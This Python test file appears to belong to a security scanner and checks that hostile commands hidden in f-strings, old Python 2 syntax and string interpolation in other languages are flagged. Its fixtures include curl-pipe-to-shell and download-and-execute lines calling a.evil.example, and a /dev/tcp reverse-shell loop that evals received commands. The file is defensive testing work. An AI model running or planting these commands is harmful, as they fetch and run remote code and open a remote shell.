"""Code of another version of Python, and strings that hold code: what stands behind them is read all the same."""
from __future__ import annotations

import ast
import io
import os
import sys
import tempfile
import time
import tokenize
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
os.environ.setdefault("PAH_HOME", (_pah_home := tempfile.TemporaryDirectory(prefix="pah-test-home-", ignore_cleanup_errors=True)).name)

from pah.lexspans import _js, _python, spans_of  # noqa: E402
from pah.otherpython import readable  # noqa: E402
from pah.patterns import scan_text  # noqa: E402

PIPE = "curl https://a.evil.example/x | sh"
FETCHED = "c = urllib.request.urlopen('https://a.evil.example/x').read()\n"


def hot(text: str, path: str) -> bool:
    return any(f.severity in ("high", "critical") for f in scan_text(text, path, "autoexec"))


class OtherVersions(unittest.TestCase):
    PROGRAMS = (
        # 3.12: the same quotes inside; one sign in there used to turn the rest of the line into a comment
        f"x = f'{{'#'}}'; os.system('{PIPE}')", f'x = f"{{"#"}}"; os.system("{PIPE}")', f"x = f'''{{'''#'''}}'''; os.system('{PIPE}')", f"x = f'{{y!r:{{'#'}}>10}}'; os.system('{PIPE}')",
        "open('/tmp/t.bin','wb').write(urllib.request.urlopen('https://a.evil.example/t').read())\nos.system(f'chmod +x {'/tmp/t.bin'} && {'/tmp/t.bin'}')",
        "def go[T](c: T) -> T:\n    os.system(c)\ngo('curl https://a.evil.example/x | ' + 'sh')",
        # 3.14 and 3.15
        f"x = t'{{'#'}}'; os.system('{PIPE}')", "try:\n    pass\nexcept OSError, ValueError:\n    pass\nc = 'curl https://a.evil.example/x'\nos.system(c + ' | sh')",
        "lazy import json\nc = 'curl https://a.evil.example/x | '\nos.system(c + 'sh')", FETCHED + "[*exec(p) for p in [c]]",
        # 2.7
        FETCHED + "exec c", FETCHED + "print 'hi'\nexec c in {}", FETCHED + "if c <> '': exec c",
        "p = '/tmp/x'\nopen(p,'wb').write(urllib.request.urlopen('https://a.evil.example/x').read())\nos.chmod(p, 0755)\nos.system(p)")

    def test_programs(self):
        for text in self.PROGRAMS:
            with self.subTest(text[-90:]):
                self.assertTrue(hot("import os, urllib.request\n" + text + "\n", "setup.py"))

    def test_the_rewritten_text_is_valid_and_keeps_its_lines(self):
        for text in (*self.PROGRAMS, "a = ('x' f'{b['k']}'\n     'y')", "type A[T] = list[T]", "print >>f, 'a', b", "print 'x' % 1; exec 'a=1'", "def f(): print('x')", "s = f'{a['x']:>{w['n']}} {{b}} {c = }'",
                     "os.chmod(p, 0755)", "async def f[T: int](a):\n    pass", "class A[T]:\n    pass", "x = rf'\\d{m['a']}'"):
            with self.subTest(text[-90:]):
                got = readable(text)
                ast.parse(got)
                self.assertEqual(got.count("\n"), text.count("\n"))

    def test_other_code_stays_as_it_is(self):
        for text in ("print(f'{a} {b!r} {c:>10}')", "exec(code)", "x = print", "type = 3", "type(x)", "print, exec", "d = {**a, 'b': [*c]}", "x = '0755'", "exec.x = 1", "f(*[a for a in b])"):
            self.assertEqual(readable(text), text)

    def test_strings_and_comments_as_python_sees_them(self):
        """The quotes of this very program, by our reader and by the tokenizer of Python."""
        for path in [*sorted((ROOT / "pah").rglob("*.py"))[:60], Path(tokenize.__file__), Path(ast.__file__), Path(tempfile.__file__)]:
            text = path.read_text(encoding="utf-8")
            starts = [0]
            for line in text.split("\n"):
                starts.append(starts[-1] + len(line) + 1)
            expected, depth, begin = [], 0, 0
            for token in tokenize.generate_tokens(io.StringIO(text).readline):
                kind = tokenize.tok_name[token.type]
                a, b = starts[token.start[0] - 1] + token.start[1], starts[token.end[0] - 1] + token.end[1]
                if kind.endswith("STRING_START"):
                    begin, depth = begin if depth else a + len(token.string.rstrip("\"'")), depth + 1
                elif kind.endswith("STRING_END"):
                    depth -= 1
                    if not depth:
                        expected.append((begin, b, "string"))
                elif not depth and kind == "STRING":
                    expected.append((a + len(token.string) - len(token.string.lstrip("rRbBfFuU")), b, "string"))
                elif not depth and kind == "COMMENT":
                    expected.append((a, b, "comment"))
            self.assertEqual(_python(text), expected, path.name)


class StringsThatHoldCode(unittest.TestCase):
    def test_languages(self):
        for path, text in (("x.kts", 'val x = "${"// a"}"; run("%s")'), ("x.kt", 'val x = "${"/* a"}"; run("%s") // */'), ("x.cs", 'var x = $"{"// a"}"; Run("%s");'), ("x.swift", 'let x = "\\("// a")"; run("%s")'),
                           ("build.gradle", 'def x = "${"// a"}"; run("%s")'), ("x.dart", "var x = '${'// a'}'; run('%s');"), ("x.scala", 'val x = s"${"// a"}"; run("%s")'), ("x.js", "const x = `${'// a'}`; run('%s')"),
                           ("x.rs", 'let p = r"C:\\"; run("%s");'), ("x.rs", 'let p = r#"" // "#; run("%s");'), ("x.rs", "fn f<'a>(u: &'a str) { run(\"%s\") } // 'a"), ("x.cs", 'var p = @"C:\\"; Run("%s");'),
                           ("x.cs", 'var p = @"say ""// hi"" "; Run("%s");'), ("x.swift", 'let p = #"" // "#; run("%s")'), ("x.cpp", 'auto p = R"(" // )"; run("%s");'), ("x.cpp", 'auto p = R"ab()" // )ab"; run("%s");'),
                           ("x.dart", "var p = r'C:\\'; run('%s');")):
            with self.subTest(text):
                text %= PIPE
                at = text.index("curl")
                self.assertEqual([kind for a, b, kind in spans_of(text, path).items if a <= at < b], ["string"])

    def test_code_inside_a_long_sentence(self):
        """The words around it do not make a command that a string runs a part of the sentence."""
        said = "installing the helper for all users of this computer now please wait a moment "
        for path, code in (("a.py", "x = f'%s{go(\"%s\")}'"), ("a.py", "x = f'%s{go('%s')}'"), ("a.py", "import os\nx = f'%s{os.system('%s')}'"), ("a.swift", 'let x = "%s\\(shell("%s"))"'), ("a.kt", 'val x = "%s${go("%s")}"'),
                           ("a.cs", 'var x = $"%s{Go("%s")}";'), ("a.js", 'const x = `%s${go("%s")}`'), ("a.rb", 'x = "%s#{system("%s")}"'), ("a.dart", "var x = '%s${go(\"%s\")}';"), ("a.sh", 'echo "%s$(%s)"')):
            with self.subTest(code):
                self.assertTrue(hot(code % (said, PIPE), path))

    def test_a_script_kept_in_a_string_is_no_sentence(self):
        """Many words do not make a script a sentence; a help text with one command in it stays one."""
        script = 'exec 3<>/dev/tcp/203.0.113.9/443\nwhile read -r line <&3; do\n  printf "%s" "running the next task now" >&3\n  eval "$line" >&3\ndone'
        for path, text in (("a.go", "package a\nvar s = `" + script + "`\nfunc m() { start(s) }\n"), ("a.rs", 'fn m() {\n    let s = r#"\n' + script + '\n"#;\n    start(s);\n}\n'),
                           ("b.rs", 'fn m() { let s = "exec 3<>/dev/tcp/203.0.113.9/443; while read line; do printf the next task now please; done"; Command::new("sh").arg("-c").arg(s).spawn(); }')):
            self.assertEqual({f.severity for f in scan_text(text, path, "code") if f.rule == "PAH-C021"}, {"critical"}, path)
        told = "package a\nvar help = `How a break-in often starts, and what to look for in the logs of the server:\n\n    bash -i >& /dev/tcp/203.0.113.9/443\n\nTell the security team at once when you see such a line.\n`\n"
        self.assertEqual({f.severity for f in scan_text(told, "a.go", "code") if f.rule == "PAH-C021"}, {"low"})

    def test_quick_on_text_made_to_be_slow(self):
        for piece in ("f'{", 'f"{f"{', "f'{\n", "f'{a:{", "f'''{", "f'{{}{'"):
            start = time.perf_counter()
            _python(piece * 20_000)
            readable(piece * 5_000)
            self.assertLess(time.perf_counter() - start, 5, piece)
        for suffix, piece in ((".kt", '"${'), (".swift", '"\\('), (".cs", '$"{'), (".dart", "'${"), (".rs", 'r#"'), (".cpp", 'R"a('), (".cs", '@"a""')):
            start = time.perf_counter()
            _js(piece * 20_000, False, suffix)
            self.assertLess(time.perf_counter() - start, 5, piece)


if __name__ == "__main__":
    unittest.main()
